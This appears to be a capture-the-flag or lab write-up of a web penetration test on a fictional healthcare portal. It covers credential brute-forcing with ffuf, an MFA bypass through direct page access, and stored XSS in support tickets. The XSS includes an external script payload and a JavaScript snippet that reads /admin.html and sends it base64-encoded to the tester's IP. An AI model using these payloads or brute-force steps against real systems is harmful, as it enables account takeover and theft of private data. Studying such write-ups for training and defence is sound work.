# Objective
Health Smarter is releasing a new portal for patients and employees to manage appointments and healthcare data. You have been hired to perform a full web application penetration test against this portal. Identify all vulnerabilities and demonstrate impact by gaining access to the admin portal (if possible).

After searching for breached credentials on DeHashed, you have identified a list of potential usernames and passwords, which are attached below.

# Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.0.16.113 -vv

Nmap scan report for 10.0.16.113
Host is up, received user-set (0.093s latency).
Scanned at 2026-12-19 23:00:19 GMT for 61s
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 61.66 seconds
```

# SSH (22)
```python
❯❯❯ ssh root@10.0.16.113                               
The authenticity of host '10.0.16.113 (10.0.16.113)' can't be established.
ED25519 key fingerprint is: SHA256:2czT+apyDRwKEjeSk/H5GAFyqLzDCPm6agO7oxVPRIw
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.0.16.113' (ED25519) to the list of known hosts.
root@10.0.16.113: Permission denied (publickey).
```

Key based auth, more secure

# HTTP (80)

I have been provided with both a username and password list

![808](Pasted%20image%2020261219230937.png)

The landing page is a login form

![](Pasted%20image%2020261219231026.png)

On attempting a login request i see it makes a request to an API

# Brute force on logon portal

Ill attempt a brute force using the user and password list given to me

Ill use ffuf to do this, since its written in Go, it will be very fast compared to caido

```python
❯❯❯ ffuf -X POST -u 'http://healthsmarter.hsm/api/login' -H 'Content-Type: application/json' --data '{"username":"USERS","password":"PASS"}' -w usernames.txt:USERS -w passwords.txt:PASS -fs 77

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : http://healthsmarter.hsm/api/login
 :: Wordlist         : USERS: /home/kali/hsm/healthsmarter/usernames.txt
 :: Wordlist         : PASS: /home/kali/hsm/healthsmarter/passwords.txt
 :: Header           : Content-Type: application/json
 :: Data             : {"username":"USERS","password":"PASS"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 77
________________________________________________

[Status: 200, Size: 39, Words: 1, Lines: 1, Duration: 401ms]
    * PASS: Care4All!
    * USERS: m.thompson@healthsmarter.hsm

:: Progress: [90000/90000] :: Job [1/1] :: 237 req/sec :: Duration: [0:04:23] :: Errors: 0 ::
```

So ill include the URL in the request making sure to use POST then set the content type, from there ill simply include both wordlists along with their placeholders, then filter out size 77, since that is the response size of invalid logons

And now i have a logon

# MFA bypass

![815](Pasted%20image%2020261219232733.png)

After using the creds i am brought here

![](Pasted%20image%2020261219232803.png)

A successful logon shows the redirect

Once the session is retrieved it then uses that session to make a GET request to `/mfa.html` 

![](Pasted%20image%2020261219233007.png)

Then a GET request to the API once again 

```python
❯❯❯ curl -X POST 'http://healthsmarter.hsm/api/session-info' -H 'Cookie: connect.sid=s%3AuVYrtIzqt_NXIDRhJYKefhlCVpuX7oJW.Fn5nYwd6Ilqy8bSkV7Emm5eDDE%2Fj%2FP0LfFVlS5qlX94' --data '{"username":"m.thompson@healthsmarter.hsm","name":"Marcus Thompson","role":"Patient","mfaVerified":true}' 
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Error</title>
</head>
<body>
<pre>Cannot POST /api/session-info</pre>
</body>
</html>
```

From this point i attempted to try and override the `mfaVerified` value to true to bypass this but this failed!

So now i want to attempt another brute force, it looks like the code expires from what the error messages say if you wait to long on that page, however the session is not invalidated, so technically it should still be possible to logon even after said 'expiry', but it is likely after 'expiry' the code changes, which may make this hard to brute force

## Auth Flow

1. POST to /api/login
2. session ID in response
3. session ID used to GET /mfa.html
4. js in /mfa.html pulls from /api/session-info to check if mfa verified already
5. if not a code will need to be inputted to be sent to /api/mfa/verify via POST

Some things ive noticed so far:
- Eventually the code generated expires, suggesting a new one is made
- Code expires very fast, making it hard to brute force
- everytime /mfa.html is loaded the js in the page runs which pulls from /api/session-info, which most of the time returns a `304 not modified` since the `mfaVerified` value is still false
- I cannot POST to /api/session-info to overwrite `mfaVerified`

```python
❯❯❯ feroxbuster -u http://healthsmarter.hsm/ --dont-filter -C 404 -x html
                                                                                                              
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://healthsmarter.hsm/
 🚩  In-Scope Url          │ healthsmarter.hsm
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 💢  Status Code Filters   │ [404]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 💲  Extensions            │ [html]
 🏁  HTTP methods          │ [GET]
 🤪  Filter Wildcards      │ false
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
302      GET        1l        4w       33c http://healthsmarter.hsm/ => http://healthsmarter.hsm/login.html
301      GET       10l       15w      153c http://healthsmarter.hsm/css => http://healthsmarter.hsm/css/
403      GET        1l        3w       23c http://healthsmarter.hsm/admin.html
200      GET      326l      742w     7034c http://healthsmarter.hsm/css/style.css
200      GET       91l      248w     3663c http://healthsmarter.hsm/login.html
403      GET        1l        3w       23c http://healthsmarter.hsm/Admin.html
403      GET        1l        3w       23c http://healthsmarter.hsm/ADMIN.html
302      GET        1l        4w       33c http://healthsmarter.hsm/dashboard.html => http://healthsmarter.hsm/login.html
302      GET        1l        4w       33c http://healthsmarter.hsm/Dashboard.html => http://healthsmarter.hsm/login.html
```

After running feroxbuster i see `dashboard.html`, and since i get assigned a session after entering the valid creds its possible i can just go to `dashboard.html`

![944](Pasted%20image%2020261220002728.png)

I have bypasses MFA

This is a simple case of broken access control, and it comes down to the fact i am given a session the moment i input valid creds, this session gets me access to `/mfa.html` but also `dashboard.html` allowing me to bypass mfa entirely

# Access to the portal as the admin

![](Pasted%20image%2020261220003319.png)

On the page there is limited functionality, however there is this support function

![](Pasted%20image%2020261220003402.png)

It is also worth noting i cant use this same session to access `/admin.html` 

![](Pasted%20image%2020261220003512.png)

After submitting a the request i see this, maybe a chance for session hijacking of the admin using some javascript

![](Pasted%20image%2020261220003612.png)

This is what that request looks like

# Session hijacking

https://github.com/TeneBrae93/xss-cookie-stealer

So to do this ill try using this tool

```python
❯❯❯ python3 xss-cookie-stealer.py 10.200.146.247
Payload: <script src="http://10.200.146.247/script.js"></script>
Files created successfully in the 'web-server' directory.
[Sun Dec 20 00:47:38 2026] PHP 8.4.28 Development Server (http://0.0.0.0:80) started
```

Ill start the server, ill then use the payload it gives me and send the request

```python
[Sun Dec 20 00:37:20 2026] PHP 8.4.28 Development Server (http://0.0.0.0:80) started
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57412 Accepted
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57412 [200]: GET /script.js
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57412 Closing
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57428 Accepted
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57428 [200]: GET /index.php?c=
[Sun Dec 20 00:37:38 2026] 10.0.16.113:57428 Closing
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57438 Accepted
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57438 [200]: GET /script.js
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57438 Closing
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57440 Accepted
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57440 [200]: GET /index.php?c=
[Sun Dec 20 00:37:39 2026] 10.0.16.113:57440 Closing
```

Then a few seconds later i get the admin accessing my ticket which renders the javascript that force the connection back to me

But the session is not being exfiltrated

![](Pasted%20image%2020261220005326.png)

The sessions have the `httponly` flag set, this is causing the issue

So i cant read the cookie but i can use his access to exfil the page contents

```javascript
<script>
var x=new XMLHttpRequest();
x.open("GET","/admin.html",false);
x.send();
new Image().src="http://10.200.146.247/?d="+btoa(unescape(encodeURIComponent(x.responseText)));
</script>
```

Since i know `/admin.html` exists ill use this payload to exfil the page contents

```python
python3 -m http.server 80
```

Ill start a server on my machine

```python
10.0.16.113 - - [20/Dec/2026 01:16:47] "GET /?d=PCFET0NUWVBFIGh0bWw+CjxodG1sIGxhbmc9ImVuIj4KPGhlYWQ+CiAgICA8bWV0YSBjaGFyc2V0PSJVVEYtOCI+CiAgICA8bWV0YSBuYW1lPSJ2aWV3cG9ydCIgY29udGVudD0id2lkdGg9ZGV2aWNlLXdpZHRoLCBpbml0aWFsLXNjYWxlPTEuMCI+CiAgICA8dGl0bGU+RXhlY3V0aXZlIFN0YWZmIFBvcnRhbCB8IEhlYWx0aCBTbWFydGVyPC90aXRsZT4KICAgIDxsaW5rIHJlbD0icHJlY29ubmVjdCIgaHJlZj0iaHR0cHM6Ly9mb250cy5nb29nbGVhcGlzLmNvbSI+CiAgICA8bGluayByZWw9InByZWNvbm5lY3QiIGhyZWY9Imh0dHBzOi8vZm9udHMuZ3N0YXRpYy5jb20iIGNyb3Nzb3JpZ2luPgogICAgPGxpbmsgaHJlZj0iaHR0cHM6Ly9mb250cy5nb29nbGVhcGlzLmNvbS9jc3MyP2ZhbWlseT1PdXRmaXQ6d2dodEA0MDA7NjAwOzcwMCZkaXNwbGF5PXN3YXAiIHJlbD0ic3R5bGVzaGVldCI+CiAgICA8bGluayByZWw9InN0eWxlc2hlZXQiIGhyZWY9Ii9jc3Mvc3R5bGUuY3NzIj4KPC9oZWFkPgo8Ym9keT4KICAgIDxoZWFkZXI+CiAgICAgICAgPGRpdiBjbGFzcz0ibG9nby1jb250YWluZXIiPgogICAgICAgICAgICA8ZGl2IGNsYXNzPSJsb2dvLWljb24iPis8L2Rpdj4KICAgICAgICAgICAgPGRpdiBjbGFzcz0ibG9nby10ZXh0Ij5IZWFsdGg8c3Bhbj5TbWFydGVyPC9zcGFuPjwvZGl2PgogICAgICAgIDwvZGl2PgogICAgICAgIDxkaXYgc3R5bGU9ImRpc3BsYXk6IGZsZXg7IGFsaWduLWl0ZW1zOiBjZW50ZXI7IGdhcDogMXJlbTsiPgogICAgICAgICAgICA8c3BhbiBpZD0idXNlckJhZGdlIiBzdHlsZT0iZm9udC13ZWlnaHQ6IDYwMDsgY29sb3I6IHZhcigtLXRleHQtbXV0ZWQpOyI+TG9hZGluZy4uLjwvc3Bhbj4KICAgICAgICAgICAgPGJ1dHRvbiBpZD0ibG9nb3V0QnRuIiBjbGFzcz0iYnRuIGJ0bi1zZWNvbmRhcnkiIHN0eWxlPSJwYWRkaW5nOiAwLjRyZW0gMC44cmVtOyBmb250LXNpemU6IDAuODVyZW07Ij5TaWduIE91dDwvYnV0dG9uPgogICAgICAgIDwvZGl2PgogICAgPC9oZWFkZXI+CgogICAgPG1haW4+CiAgICAgICAgPGRpdiBjbGFzcz0iZGFzaGJvYXJkLWNvbnRhaW5lciIgc3R5bGU9ImdyaWQtdGVtcGxhdGUtY29sdW1uczogMWZyOyI+CiAgICAgICAgICAgIDwhLS0gV2VsY29tZSBIZWFkZXIgLS0+CiAgICAgICAgICAgIDxkaXYgY2xhc3M9ImRhc2hib2FyZC1oZWFkZXIiPgogICAgICAgICAgICAgICAgPGRpdj4KICAgICAgICAgICAgICAgICAgICA8aDEgc3R5bGU9ImZvbnQtc2l6ZTogMS41cmVtOyBtYXJnaW4tYm90dG9tOiAwLjI1cmVtOyI+RXhlY3V0aXZlIFN0YWZmIERhc2hib2FyZDwvaDE+CiAgICAgICAgICAgICAgICAgICAgPHAgc3R5bGU9ImNvbG9yOiB2YXIoLS10ZXh0LW11dGVkKTsgZm9udC1zaXplOiAwLjlyZW07Ij5JbnRlcm5hbCBjbGluaWNhbCBhZG1pbmlzdHJhdGl2ZSB3b3JrZmxvdywgc3VwcG9ydCByZXZpZXcsIGFuZCBhdWRpdCBjb250cm9scy48L3A+CiAgICAgICAgICAgICAgICA8L2Rpdj4KICAgICAgICAgICAgPC9kaXY+CgogICAgICAgICAgICA8IS0tIEZsYWcgMiBBcmVhIChSZXF1aXJlbWVudCA1KSAtLT4KICAgICAgICAgICAgPGRpdiBjbGFzcz0iZGFzaGJvYXJkLWNhcmQiIHN0eWxlPSJib3JkZXItY29sb3I6ICNmY2E1YTU7IGJhY2tncm91bmQ6ICNmZmZkZmQ7Ij4KICAgICAgICAgICAgICAgIDxoMiBzdHlsZT0iZm9udC1zaXplOiAxLjI1cmVtOyBib3JkZXItYm90dG9tOiAycHggc29saWQgI2ZlZTJlMjsgcGFkZGluZy1ib3R0b206IDAuNXJlbTsgY29sb3I6ICNiOTFjMWM7Ij4KICAgICAgICAgICAgICAgICAgICBBZG1pbmlzdHJhdGl2ZSBGbGFnCiAgICAgICAgICAgICAgICA8L2gyPgogICAgICAgICAgICAgICAgCiAgICAgICAgICAgICAgICA8ZGl2IGNsYXNzPSJiYWRnZS1mbGFnIiBzdHlsZT0iYmFja2dyb3VuZDogI2ZlZTJlMjsgY29sb3I6ICNiOTFjMWM7IGJvcmRlci1jb2xvcjogcmdiYSgxODUsIDI4LCAyOCwgMC4yKTsiPgogICAgICAgICAgICAgICAgICAgIDxzcGFuPkZMQUcgMiAoWFNTICYgQWRtaW4gRXhmaWx0cmF0aW9uKTo8L3NwYW4+CiAgICAgICAgICAgICAgICAgICAgSFNNezM1ZGNhMTVhMGViOTRiZDc4MWY4MmZmNDVmMDcwYmZmfQogICAgICAgICAgICAgICAgPC9kaXY+CiAgICAgICAgICAgIDwvZGl2PgoKICAgICAgICAgICAgPCEtLSBTdXBwb3J0IFRpY2tldCBGZWVkIC0tPgogICAgICAgICAgICA8ZGl2IGNsYXNzPSJkYXNoYm9hcmQtY2FyZCI+CiAgICAgICAgICAgICAgICA8aDIgc3R5bGU9ImZvbnQtc2l6ZTogMS4yNXJlbTsgYm9yZGVyLWJvdHRvbTogMnB4IHNvbGlkIHZhcigtLXByaW1hcnktbGlnaHQpOyBwYWRkaW5nLWJvdHRvbTogMC41cmVtOyBjb2xvcjogdmFyKC0tcHJpbWFyeS1ob3Zlcik7Ij4KICAgICAgICAgICAgICAgICAgICBJbmNvbWluZyBIZWxwZGVzayBSZXF1ZXN0cwogICAgICAgICAgICAgICAgPC9oMj4KCiAgICAgICAgICAgICAgICA8ZGl2IGlkPSJ0aWNrZXRzRmVlZCIgY2xhc3M9InRpY2tldC1saXN0Ij4KICAgICAgICAgICAgICAgICAgICA8cCBzdHlsZT0iY29sb3I6IHZhcigtLXRleHQtbXV0ZWQpOyBmb250LXN0eWxlOiBpdGFsaWM7Ij5Mb2FkaW5nIGNsaW5pY2FsIHN1cHBvcnQgdGlja2V0cy4uLjwvcD4KICAgICAgICAgICAgICAgIDwvZGl2PgogICAgICAgICAgICA8L2Rpdj4KICAgICAgICA8L2Rpdj4KICAgIDwvbWFpbj4KCiAgICA8Zm9vdGVyPgogICAgICAgICZjb3B5OyAyMDI2IEhlYWx0aCBTbWFydGVyIEluYy4KICAgIDwvZm9vdGVyPgoKICAgIDxzY3JpcHQ+CiAgICAgICAgLy8gQ2hlY2sgc2Vzc2lvbiBhbmQgZGlzcGxheSB1c2VyIG5hbWUgKG11c3QgYmUgQWRtaW4pCiAgICAgICAgYXN5bmMgZnVuY3Rpb24gbG9hZFNlc3Npb24oKSB7CiAgICAgICAgICAgIHRyeSB7CiAgICAgICAgICAgICAgICBjb25zdCByZXMgPSBhd2FpdCBmZXRjaCgnL2FwaS9zZXNzaW9uLWluZm8nKTsKICAgICAgICAgICAgICAgIGlmICghcmVzLm9rKSB7CiAgICAgICAgICAgICAgICAgICAgd2luZG93LmxvY2F0aW9uLmhyZWYgPSAnL2xvZ2luLmh0bWwnOwogICAgICAgICAgICAgICAgICAgIHJldHVybjsKICAgICAgICAgICAgICAgIH0KICAgICAgICAgICAgICAgIGNvbnN0IGRhdGEgPSBhd2FpdCByZXMuanNvbigpOwogICAgICAgICAgICAgICAgaWYgKGRhdGEucm9sZSAhPT0gJ0FkbWluJykgewogICAgICAgICAgICAgICAgICAgIGRvY3VtZW50LmJvZHkuaW5uZXJIVE1MID0gJzxtYWluPjxkaXYgY2xhc3M9ImF1dGgtd3JhcHBlciI+PGRpdiBjbGFzcz0iYXV0aC1oZWFkZXIiPjxoMSBzdHlsZT0iY29sb3I6cmVkIj5BY2Nlc3MgRGVuaWVkPC9oMT48cD5Zb3UgZG8gbm90IGhhdmUgYWRtaW5pc3RyYXRpdmUgcHJpdmlsZWdlcyB0byBhY2Nlc3MgdGhpcyBhcmVhLjwvcD48YnI+PGEgaHJlZj0iL2Rhc2hib2FyZC5odG1sIiBjbGFzcz0iYnRuIj5CYWNrIHRvIERhc2hib2FyZDwvYT48L2Rpdj48L2Rpdj48L21haW4+JzsKICAgICAgICAgICAgICAgICAgICByZXR1cm47CiAgICAgICAgICAgICAgICB9CiAgICAgICAgICAgICAgICBkb2N1bWVudC5nZXRFbGVtZW50QnlJZCgndXNlckJhZGdlJykudGV4dENvbnRlbnQgPSBgJHtkYXRhLm5hbWV9ICgke2RhdGEucm9sZX0pYDsKICAgICAgICAgICAgICAgIGxvYWRUaWNrZXRzKCk7CiAgICAgICAgICAgIH0gY2F0Y2ggKGVycikgewogICAgICAgICAgICAgICAgd2luZG93LmxvY2F0aW9uLmhyZWYgPSAnL2xvZ2luLmh0bWwnOwogICAgICAgICAgICB9CiAgICAgICAgfQoKICAgICAgICAvLyBGZXRjaCBzdXBwb3J0IHRpY2tldHMKICAgICAgICBhc3luYyBmdW5jdGlvbiBsb2FkVGlja2V0cygpIHsKICAgICAgICAgICAgdHJ5IHsKICAgICAgICAgICAgICAgIGNvbnN0IHJlcyA9IGF3YWl0IGZldGNoKCcvYXBpL2FkbWluL3RpY2tldHMnKTsKICAgICAgICAgICAgICAgIGlmICghcmVzLm9rKSByZXR1cm47CiAgICAgICAgICAgICAgICBjb25zdCB0aWNrZXRzID0gYXdhaXQgcmVzLmpzb24oKTsKICAgICAgICAgICAgICAgIAogICAgICAgICAgICAgICAgY29uc3QgZmVlZCA9IGRvY3VtZW50LmdldEVsZW1lbnRCeUlkKCd0aWNrZXRzRmVlZCcpOwogICAgICAgICAgICAgICAgaWYgKHRpY2tldHMubGVuZ3RoID09PSAwKSB7CiAgICAgICAgICAgICAgICAgICAgZmVlZC5pbm5lckhUTUwgPSAnPHAgc3R5bGU9ImNvbG9yOiB2YXIoLS10ZXh0LW11dGVkKTsgZm9udC1zdHlsZTogaXRhbGljOyI+Tm8gcGVuZGluZyBzdXBwb3J0IHJlcXVlc3RzLjwvcD4nOwogICAgICAgICAgICAgICAgICAgIHJldHVybjsKICAgICAgICAgICAgICAgIH0KCiAgICAgICAgICAgICAgICBmZWVkLmlubmVySFRNTCA9ICcnOwogICAgICAgICAgICAgICAgdGlja2V0cy5mb3JFYWNoKHRpY2tldCA9PiB7CiAgICAgICAgICAgICAgICAgICAgY29uc3QgY2FyZCA9IGRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoJ2RpdicpOwogICAgICAgICAgICAgICAgICAgIGNhcmQuY2xhc3NOYW1lID0gJ3RpY2tldC1jYXJkJzsKICAgICAgICAgICAgICAgICAgICBjYXJkLmlubmVySFRNTCA9IGAKICAgICAgICAgICAgICAgICAgICAgICAgPGRpdiBjbGFzcz0idGlja2V0LW1ldGEiPgogICAgICAgICAgICAgICAgICAgICAgICAgICAgPHNwYW4+RnJvbTogPHN0cm9uZz4ke2VzY2FwZUh0bWwodGlja2V0Lm5hbWUpfTwvc3Ryb25nPiAoJHtlc2NhcGVIdG1sKHRpY2tldC51c2VybmFtZSl9KTwvc3Bhbj4KICAgICAgICAgICAgICAgICAgICAgICAgICAgIDxzcGFuPiR7ZXNjYXBlSHRtbCh0aWNrZXQuY3JlYXRlZEF0KX08L3NwYW4+CiAgICAgICAgICAgICAgICAgICAgICAgIDwvZGl2PgogICAgICAgICAgICAgICAgICAgICAgICA8ZGl2IGNsYXNzPSJ0aWNrZXQtc3ViamVjdCI+U3ViamVjdDogJHtlc2NhcGVIdG1sKHRpY2tldC5zdWJqZWN0KX08L2Rpdj4KICAgICAgICAgICAgICAgICAgICAgICAgPGRpdiBjbGFzcz0idGlja2V0LW1lc3NhZ2UiPiR7dGlja2V0Lm1lc3NhZ2V9PC9kaXY+CiAgICAgICAgICAgICAgICAgICAgYDsKICAgICAgICAgICAgICAgICAgICBmZWVkLmFwcGVuZENoaWxkKGNhcmQpOwoKICAgICAgICAgICAgICAgICAgIAogICAgICAgICAgICAgICAgICAgIGNvbnN0IHNjcmlwdHMgPSBjYXJkLnF1ZXJ5U2VsZWN0b3JBbGwoJ3NjcmlwdCcpOwogICAgICAgICAgICAgICAgICAgIHNjcmlwdHMuZm9yRWFjaChvbGRTY3JpcHQgPT4gewogICAgICAgICAgICAgICAgICAgICAgICBjb25zdCBuZXdTY3JpcHQgPSBkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdzY3JpcHQnKTsKICAgICAgICAgICAgICAgICAgICAgICAgQXJyYXkuZnJvbShvbGRTY3JpcHQuYXR0cmlidXRlcykuZm9yRWFjaChhdHRyID0+IG5ld1NjcmlwdC5zZXRBdHRyaWJ1dGUoYXR0ci5uYW1lLCBhdHRyLnZhbHVlKSk7CiAgICAgICAgICAgICAgICAgICAgICAgIG5ld1NjcmlwdC5hcHBlbmRDaGlsZChkb2N1bWVudC5jcmVhdGVUZXh0Tm9kZShvbGRTY3JpcHQuaW5uZXJIVE1MKSk7CiAgICAgICAgICAgICAgICAgICAgICAgIG9sZFNjcmlwdC5wYXJlbnROb2RlLnJlcGxhY2VDaGlsZChuZXdTY3JpcHQsIG9sZFNjcmlwdCk7CiAgICAgICAgICAgICAgICAgICAgfSk7CiAgICAgICAgICAgICAgICB9KTsKICAgICAgICAgICAgfSBjYXRjaCAoZXJyKSB7CiAgICAgICAgICAgICAgICBjb25zb2xlLmVycm9yKCdFcnJvciBsb2FkaW5nIHRpY2tldHM6JywgZXJyKTsKICAgICAgICAgICAgfQogICAgICAgIH0KCiAgICAgICAgZnVuY3Rpb24gZXNjYXBlSHRtbCh0ZXh0KSB7CiAgICAgICAgICAgIGlmICghdGV4dCkgcmV0dXJuICcnOwogICAgICAgICAgICByZXR1cm4gdGV4dC50b1N0cmluZygpCiAgICAgICAgICAgICAgICAucmVwbGFjZSgvJi9nLCAiJmFtcDsiKQogICAgICAgICAgICAgICAgLnJlcGxhY2UoLzwvZywgIiZsdDsiKQogICAgICAgICAgICAgICAgLnJlcGxhY2UoLz4vZywgIiZndDsiKQogICAgICAgICAgICAgICAgLnJlcGxhY2UoLyIvZywgIiZxdW90OyIpCiAgICAgICAgICAgICAgICAucmVwbGFjZSgvJy9nLCAiJiMwMzk7Iik7CiAgICAgICAgfQoKICAgICAgICAvLyBTaWduIE91dCBCdXR0b24KICAgICAgICBkb2N1bWVudC5nZXRFbGVtZW50QnlJZCgnbG9nb3V0QnRuJykuYWRkRXZlbnRMaXN0ZW5lcignY2xpY2snLCBhc3luYyAoKSA9PiB7CiAgICAgICAgICAgIGF3YWl0IGZldGNoKCcvYXBpL2xvZ291dCcsIHsgbWV0aG9kOiAnUE9TVCcgfSk7CiAgICAgICAgICAgIHdpbmRvdy5sb2NhdGlvbi5ocmVmID0gJy9sb2dpbi5odG1sJzsKICAgICAgICB9KTsKCiAgICAgICAgbG9hZFNlc3Npb24oKTsKICAgIDwvc2NyaXB0Pgo8L2JvZHk+CjwvaHRtbD4K
```

Then i get a response

```python
❯❯❯ echo '<base64 response>' | base64 -d | tee admin.html
```

Ill then put this output into a html page

```python
❯❯❯ chromium admin.html
```

Then ill open the file in chromium, and turn off javascript to stop it redirecting to `/login.html`

![](Pasted%20image%2020261220012430.png)

And now i have the final flag






